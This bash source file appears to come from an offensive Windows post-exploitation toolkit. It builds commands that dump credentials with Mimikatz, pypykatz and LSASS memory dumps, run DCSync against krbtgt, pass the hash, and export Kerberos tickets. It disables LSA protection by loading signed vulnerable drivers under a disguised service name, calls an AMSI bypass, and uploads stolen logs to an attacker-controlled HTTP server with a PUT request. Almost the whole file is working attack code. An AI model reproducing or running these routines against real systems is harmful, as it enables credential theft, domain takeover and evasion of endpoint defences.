#!/bin/bash

get_ntlm_hash_from_mimikatz_log_lsadump_sam() {

    if [[ -z "$target_username" ]]; then
        echo "Target username must be set before running Mimikatz."
        return 1
    fi
    if [[ ! -f "$mimikatz_log" ]] || [[ ! -s "$mimikatz_log" ]]; then
        echo "Mimikatz log file $mimikatz_log not found or empty."
        return 1
    fi    
    echo "Extracting NTLM hash for user $target_username from $mimikatz_log..."
    ntlm_hash=$(awk '
        /User : '"$target_username"'/ {
            if (getline > 0 && /NTLM/) {
                print $3;
            }
        }
    ' "$mimikatz_log")
    echo "ntlm_hash: $ntlm_hash"
}

run_mimikatz_lsadump_sam() {

    if [[ -z "$mimikatz_log" ]]; then
        mimikatz_log="mimikatz_lsadump_sam.log"
    fi
    echo "Running Mimikatz to dump SAM and LSADump..."
    echo '.\mimikatz.exe "privilege::debug" "token:elevate" "lsadump::sam" exit > $mimikatz_log'
    upload_file "$mimikatz_log"
    if ! get_ntlm_hash_from_mimikatz_log_lsadump_sam; then
        echo "Failed to extract NTLM hash from Mimikatz log."
        return 1
    fi
    if [[ -z "$ntlm_hash" ]]; then
        echo "NTLM hash for user $target_username not found in Mimikatz log."
        return 1
    fi
    echo "$ntlm_hash" > "hashes.$target_username"
    hash_file="hashes.$target_username"
    hashcat_ntlm
}

run_mimikatz_dcsync() {
    run_dcsync_mimikatz
}

run_mimikatz_kbtickets() {
    local unc_path="$1"
    if [ -z "$unc_path" ]; then
        echo "UNC path is required for running mimikatz kbtickets."
        exit 1
    fi
    if [[ -z "$mimiktaz_log" ]]; then
        mimikatz_log="mimikatz_kbtickets.log"
    fi
    if [[ -z "$http_ip" ]] || [[ -z "$http_port" ]]; then
        echo "HTTP IP address and port must be set before running mimikatz kbtickets."
        return 1
    fi
    echo '.\mimikatz.exe "privilege::debug" exit;'
    echo 'dir '"$unc_path"';'
    echo '.\mimikatz.exe "sekurlsa::tickets" exit > '"$mimikatz_log"';'
    echo 'iwr -Uri http://'"$http_ip"':'"$http_port"'/'"$mimikatz_log"' -Infile '"$mimikatz_log"' -Method Put;'
}

run_mimikatz_export_tickets() {
    echo '.\mimikatz.exe "privilege::debug" "sekurlsa::tickets /export" exit;'
}

get_ntlm_hash_from_mimikatz_log_logonpasswords() {
    if [[ -z "$mimikatz_log" ]]; then
        mimikatz_log="mimikatz_logonpasswords.log"
    fi
    if [[ ! -f "$mimikatz_log" ]]; then
        echo "$mimikatz_log not found, cannot extract NTLM hash"
        return 1
    fi
    if [[ -z "$target_username" ]]; then
        echo "Target username must be set before running."
        return 1
    fi
    if [[ -z "$target_domain" ]]; then
        echo "Target domain must be set before running."
        return 1       
    fi
    dos2unix "$mimikatz_log" >> /dev/null 2>&1
    ntlm_hash=$(awk '
        /'"$target_username"'/ {
            if (getline > 0 && /'"$target_domain"'/) {            
                if (getline > 0 && /NTLM/) {
                    print $4
                }
            }
        }
    ' "$mimikatz_log" | head -n 1)
    write_ntlm_hash_to_file
    echo "$ntlm_hash"
}



get_ntlm_hash_from_mimikatz_log_lsadump() {
    if [[ -z "$mimikatz_log" ]]; then
        mimikatz_log="mimikatz_lsadump.log"
    fi
    if [[ ! -f "$mimikatz_log" ]]; then
        echo "$mimikatz_log not found, cannot extract NTLM hash"
        return 1
    fi
    if [[ -z "$target_username" ]]; then
        echo "Target username must be set before running."
        return 1
    fi
    dos2unix "$mimikatz_log" >> /dev/null 2>&1
    domain_sid=$(cat "$mimikatz_log" | grep -oP 'Domain.*/ \K.*')
    ntlm_hash=$(awk '
        /User : '"$target_username"'/ {
            if (getline > 0 && /LM/) {
                if (getline > 0 && /NTLM/) {
                    print $3
                }
            }
        }
    ' "$mimikatz_log" )
    write_ntlm_hash_to_file
    echo "$ntlm_hash"

}

write_ntlm_hash_to_file() {
    if [[ -z "$ntlm_hash" ]]; then
        echo "NTLM hash is not set, cannot write to file." >> $trail_log
        return 1
    fi

    if [[ ! -z "$target_username" ]]; then
        if [[ ! -z "$target_domain" ]]; then
            hash_file="hashes.$target_domain.$target_username"
        else
            hash_file="hashes.$target_username"
        fi
    fi
    if [[ -f "$hash_file" ]]; then
        echo "$hash_file already exists, skipping writing NTLM hash." >> $trail_log
        return 0
    fi
    echo "$ntlm_hash" > "$hash_file"
}

download_mimikatz() {    
    if [[ ! -z $compile_mimikatz ]] && [[ $compile_mimikatz == "false" ]]; then
        if [[ -z $target_architecture ]] || [[ $target_architecture == "x64" ]]; then
            cp /usr/share/windows-resources/mimikatz/x64/mimikatz.exe .
            cp /usr/share/windows-resources/mimikatz/x64/mimidrv.sys .
        else
            cp /usr/share/windows-resources/mimikatz/Win32/mimikatz.exe .
            cp /usr/share/windows-resources/mimikatz/Win32/mimidrv.sys .
        fi
    else
        build_mimikatz
        cp "$target_build_dir/mimikatz.exe" .
        if [[ -z $target_architecture ]] || [[ $target_architecture == "x64" ]]; then
            cp /usr/share/windows-resources/mimikatz/x64/mimidrv.sys .
        else
            cp /usr/share/windows-resources/mimikatz/Win32/mimidrv.sys .
        fi
    fi
    generate_windows_download "mimikatz.exe"
    generate_windows_download "mimidrv.sys"
}

download_invoke_mimikatz() {
    local url="https://raw.githubusercontent.com/mattifestation/PowerSploit/master/Exfiltration/Invoke-Mimikatz.ps1"
    wget "$url" -O "Invoke-Mimikatz.ps1"
    generate_iwr_cradle "Invoke-Mimikatz.ps1" 
}

build_minidump() {
    if [[ -z "$minidump_src_dir" ]]; then
        minidump_src_dir="MiniDump"
    fi
    if [[ -d "$minidump_src_dir" ]]; then
        rm -rf "$minidump_src_dir"
    fi
    cp -rf "$SCRIPTDIR/../cs/MiniDump" "$minidump_src_dir"
    if [[ ! -f $minidump_src_dir/${minidump_src_dir}.csproj ]]; then
        mv "$minidump_src_dir/MiniDump.csproj" "${minidump_src_dir}/${minidump_src_dir}.csproj"
    fi
    build_dotnet "$minidump_src_dir"
    unzip -o "$target_build_dir.zip"

    output_cmd="$(generate_windows_download "$target_build_dir/$minidump_src_dir.exe" "MiniDump.exe")"
    output_cmd+="$temp_dir\\$minidump_src_dir.exe;"
}

run_disable_ppl_mimidrv() {
    set_windows_temp_dir
    local command
    if [[ ! -f "mimidrv.sys" ]]; then
        download_mimikatz
    fi
    local output_cmd
    command+="$(generate_windows_download "mimidrv.sys")"
    command+="sc create mimidrv type= kernel start= demand binPath= $temp_dir\\mimidrv.sys;"
    command+="sc start mimidrv;"
    command+="$(get_amsi_bypass)"
    command+="$(download_invoke_mimikatz)"
    command+='Invoke-Mimikatz -Command "`"!processprotect /process:lsass /remove`"";'
    local dump_method="minidump"
    run_dump_lsass
    command+="$output_cmd"
    echo "$command"
}

run_mimikatz_logonpasswords() {
    prepare_mimikatz
    echo ".\\$mimikatz_exe_filename \"$mimikatz_privilege_debug\" \"$mimikatz_mimidrv\" \"$mimikatz_processprotect\" \"$mimikatz_logonpasswords\" exit > $mimikatz_log"
    echo ".\\$mimikatz_exe_filename \"$mimikatz_privilege_debug\" \"$mimikatz_logonpasswords\" exit > $mimikatz_log"
    echo ".\\$mimikatz_exe_filename \"$mimikatz_logonpasswords\" exit > $mimikatz_log"
    upload_file "$mimikatz_log"
}

build_mimikatz() {
    local url="https://github.com/gentilkiwi/mimikatz/archive/refs/heads/master.zip"
    download_git_masterzip "$url" "mimikatz"
    if [[ -z $target_architecture ]] || [[ $target_architecture == "x64" ]]; then
        msbuild_platform="x64"
    else
        msbuild_platform="Win32"
    fi
    if cat mimikatz/mimilove/mimilove.c | grep -q "#pragma warning(suppress : 4996)"; then
        echo "Warning suppression already present"
    else
        sed -i 's/^\([[:space:]]*\)\(.*GetVersionEx.*\)/\1#pragma warning(suppress : 4996)\n\1\2/' mimikatz/mimilove/mimilove.c
    fi
    local target_architecture_original="$target_architecture"
    target_architecture=
    msbuild_additional_options="\"/p:VCTargetsPath=C:\\Program Files\\Microsoft Visual Studio\\2022\\Community\\MSBuild\\Microsoft\\VC\\v170\\\\\" "
    msbuild_additional_options+="\"/p:CurrentVCTargetsPath=C:\\Program Files\\Microsoft Visual Studio\\2022\\Community\\MSBuild\\Microsoft\\VC\\v170\\\\\" "
    msbuild_additional_options+="/p:SDLCheck=false /p:TreatWarningAsError=false "    
    msbuild_use_nuget_restore="false"
    build_windows_msbuild "mimikatz"
    unzip -o "$target_build_dir.zip"
    generate_windows_download "$target_build_dir/mimikatz.exe" "mimikatz.exe"
    target_architecture="$target_architecture_original"

}

prepare_mimikatz() {
    if [[ -z $mimikatz_log ]]; then
        if [[ -z $target_ip ]]; then
            target_ip="$ip"
        fi
        mimikatz_log="mimikatz_$target_ip.log"
    fi
    if [[ -z $mimikatz_exe_filename ]]; then
        mimikatz_exe_filename="mimikatz.exe"
    fi
    if [[ -z $mimikatz_privilege_debug ]]; then
        mimikatz_privilege_debug="privilege::debug"
    fi
    if [[ -z $mimikatz_mimidrv ]]; then
        mimikatz_mimidrv="!+"
    fi
    if [[ -z $mimikatz_processprotect ]]; then
        mimikatz_processprotect="!processprotect /process:lsass.exe /remove"
    fi
    if [[ -z $mimikatz_logonpasswords ]]; then
        mimikatz_logonpasswords="sekurlsa::logonpasswords"
    fi
    if [[ -z $mimikatz_pth ]]; then
        mimikatz_pth="sekurlsa::pth"
    fi
}

run_mimikatz_pth() {
    prepare_mimikatz    

    local mimikatz_target_domain=""
    if [[ ! -z $domain ]]; then
        mimikatz_target_domain="/domain:$domain"
    fi
    local mimikatz_target_username=""
    if [[ ! -z $username ]]; then
        mimikatz_target_username="/user:$username"
    fi
    local  mimikatz_ntlm_hash=""
    if [[ ! -z $ntlm_hash ]]; then
        mimikatz_ntlm_hash="/ntlm:$ntlm_hash"
    fi
    local mimikatz_run_program=""
    if [[ ! -z $mimikatz_target_program ]]; then
        mimikatz_run_program="/run:\\\"$mimikatz_target_program\\\""
    fi
    local powershell_stop_parsing=""
    if [[ $current_shell == "powershell" ]]; then
        powershell_stop_parsing="--%"
    fi
    echo ".\\$mimikatz_exe_filename  $powershell_stop_parsing \"$mimikatz_privilege_debug\" \"$mimikatz_pth $mimikatz_target_username $mimikatz_target_domain $mimikatz_ntlm_hash $mimikatz_run_program\" exit"
}

perform_dcsync_mimikatz() {
    echo "Performing DCSync with Mimikatz"
    if [[ -z "$mimikatz_log" ]]; then
        mimikatz_log="mimikatz.log"
        echo "Mimikatz log filename not set, using default: $mimikatz_log"
    fi
    if [[ -z $domain ]]; then
        echo "Domain must be set for DCSync."
        return 1
    fi
    if [[ $domain == *"."* ]]; then
        domain=${domain%%.*}
    fi
    if [[ -z $target_domain_fqdn ]]; then
        echo "Target domain FQDN must be set for DCSync."
        return 1
    fi
    if [[ -z $target_dcsync_username ]]; then
        target_dcsync_username="krbtgt"
        echo "Target DCSync username not set, defaulting to krbtgt."
    fi
    echo ".\\mimikatz.exe \"privilege::debug\" \"token::elevate\" \"lsadump::dcsync /domain:$target_domain_fqdn /user:$domain\\$target_dcsync_username\" \"exit\" > $mimikatz_log"
    echo "\$ntlm_hash = get-content $mimikatz_log | Select-String 'NTLM:' | ForEach-Object { (\$_ -split 'NTLM:')[1].Trim() }"
    echo "get-content $mimikatz_log | Select-String 'aes256_hmac' | ForEach-Object { if (\$_ -match \".*:\s*([a-f0-9]{64})\" ) {\$aes256_hash = \$matches[1] } }"

}

download_sharpkatz() {
    build_sharpkatz
}

build_sharpkatz() {
    local url="https://github.com/b4rtik/SharpKatz/archive/refs/heads/master.zip"
    download_git_masterzip "$url" "SharpKatz"
    sed -E -i 's/v4\.0/v4\.8/g' SharpKatz/SharpKatz/SharpKatz.csproj
    msbuild_use_nuget_restore=true
    build_windows_msbuild "SharpKatz"
    unzip -o "$target_build_dir.zip"
    generate_windows_download "$target_build_dir/SharpKatz.exe" "SharpKatz.exe"

}

perform_pplkiller_lsass_dump() {
    local command
    create_windows_temp_dir
    build_pplkiller
    command+=$output_cmd
    run_pplkiller
    command+=$output_cmd
    run_dump_lsass
    command+=$output_cmd
    echo "$command"
}

build_pplkiller() {
    local url="https://github.com/RedCursorSecurityConsulting/PPLKiller/archive/refs/heads/master.zip"
    download_git_masterzip "$url" "PPLKiller"
    local msbuild_platform="x64"
    local msbuild_output_dir_path=".\\"
    build_windows_msbuild "PPLKiller"
    unzip -o "$target_build_dir.zip"
    cp PPLKiller/driver/RTCore64.sys .
    cp PPLKiller/driver/RTCore32.sys .
    output_cmd=$(generate_windows_download "$target_build_dir/PPLKiller.exe" "PPLKiller.exe")
    output_cmd+=$(generate_windows_download "RTCore64.sys")
    output_cmd+=$(generate_windows_download "RTCore32.sys")
    echo "$output_cmd"
}

run_pplkiller() {
    set_windows_temp_dir
    output_cmd="mkdir -p c:\\windows\\system32\\config\\systemprofile\\AppData\\Local\\Temp;"
    output_cmd+="copy $temp_dir\\RTCore64.sys c:\\windows\\system32\\config\\systemprofile\\AppData\\Local\\Temp\\RTCore64.sys;"
    output_cmd+="sc.exe create RTCore64 type= kernel start= auto binPath= $temp_dir\\RTCore64.sys DisplayName= \"Micro - Star MSI Afterburner\";"
    output_cmd+="net start RTCore64;"
    output_cmd+="$temp_dir\\PPLKiller.exe /installDriver;"
    output_cmd+="$temp_dir\\PPLKiller.exe /disableLSAProtection;"
    echo "$output_cmd"
}

download_pplcontrol() {
    build_pplcontrol
}

build_pplcontrol() {
    local url="https://github.com/itm4n/PPLcontrol/archive/refs/heads/master.zip"
    download_git_masterzip "$url" "PPLcontrol"
    local msbuild_platform="x64"
    build_windows_msbuild "PPLcontrol"
    unzip -o "$target_build_dir.zip"
    generate_windows_download "$target_build_dir/PPLcontrol.exe" "PPLcontrol.exe"
}

download_procdump() {
    if [[ ! -f "/tmp/Procdump.zip" ]]; then
        wget "https://download.sysinternals.com/files/Procdump.zip" -O /tmp/Procdump.zip >> "$trail_log"
    fi
    if [[ ! -f "procdump.exe" ]]; then
        unzip -u /tmp/Procdump.zip -d /tmp >> "$trail_log"
        cp /tmp/procdump.exe .
    fi
    if [[ ! -z $temp_dir ]]; then
        generate_windows_download procdump.exe "$temp_dir\\procdump.exe"
    else
        generate_windows_download procdump.exe
    fi

}

run_dump_lsass() {
    if [[ -z $target_hostname ]]; then
        echo "Warning. Set the target_hostname before dumping"
        target_hostname="$ip"
    fi
    if [[ -z $target_folder ]]; then
        target_folder="C:\\Windows\\Tasks"
    fi
    if [[ -z $dump_method ]]; then
        dump_method="rundll32, procdump, minidump"
    fi
    local command
    if [[ ! -z $dump_method ]] && [[ $dump_method == *"rundll32"* ]]; then
        command+='$LsassPid = (Get-Process lsass).Id;'
        command+="rundll32.exe C:\\windows\\system32\\comsvcs.dll, MiniDump \$LsassPid $target_folder\\lsass.dmp full;"
    fi
    if [[ ! -z $dump_method ]] && [[ $dump_method == *"procdump"* ]]; then
        command+="$(download_procdump)"
        if [[ ! -z $temp_dir ]]; then
            command+="cd $temp_dir;"
        fi
        command+=".\procdump.exe -accepteula -ma lsass.exe $target_folder\lsass.dmp;"
    fi
    if [[ ! -z $dump_method ]] && [[ $dump_method == *"minidump"* ]]; then
        run_minidump_powershell
        command+="$output_cmd"
    fi
    command+="$(upload_file "lsass-$target_hostname.dmp" "$target_folder\\lsass.dmp")"
    echo "$command"
    output_cmd="$command"
}

run_pypykatz_lsadump() {
    if [[ -z $target_hostname ]]; then
        echo "Warning. Set the target_hostname before running pypykatz"
    fi
    local lsass_json="lsass-$target_hostname.json"
    local lsass_dump="lsass-$target_hostname.dmp"
    if [[ ! -f "$lsass_dump" ]]; then
        echo "Warning. lsass dump for $target_hostname not found."
        return 1
    fi
    if [[ ! -f "$lsass_json" ]]; then
        if [[ ! -f "$lsass_dump" ]]; then
            echo "Warning. lsass dump for $target_hostname not found."
            return 1
        fi
        pypykatz lsa minidump "$lsass_dump" --json -o "$lsass_json"
    fi
    if [[ ! -z $target_username ]]; then
        jq -r '."'"$lsass_dump"'".logon_sessions[].msv_creds[0] | select (.username == "'$target_username'") |  {username: .username, ntlm: .NThash}' "$lsass_json"
        ntlm_hash=$(jq -r '."'"$lsass_dump"'".logon_sessions[].msv_creds[0] | select (.username == "'$target_username'") |  .NThash' "$lsass_json" | head -n 1)
        echo "NTLM hash for $target_username on $target_hostname: $ntlm_hash"
        password=$(jq -r '."'"$lsass_dump"'".logon_sessions[].kerberos_creds[] | select (.username == "'$target_username'") |  .password | select (. != null)' "$lsass_json" | head -n 1)
        echo "Password for $target_username on $target_hostname: $password"
    else
        jq -r '."'"$lsass_dump"'".logon_sessions[].msv_creds[0] | select (.username != null ) |  {username: .username, ntlm: .NThash}' "$lsass_json"
    fi
}

get_lsass_protected() {
    echo "Get-ItemProperty -Path \"HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\" -Name \"RunAsPPL\", \"RunAsPPLBoot\" -ErrorAction SilentlyContinue"
}

run_mimikatz_remove_ppl() {

    download_mimikatz
    generate_windows_download  mimidrv.sys
    echo "sc.exe create mimidrv binPath= $temp_dir\\mimidrv.sys type= kernel start= demand"
    echo "sc.exe start mimidrv"
    get_amsi_bypass
    download_invoke_mimikatz
    echo "Invoke-Mimikatz -Command \"\`\"!processprotect /process:lsass.exe /remove\`\"\""

}
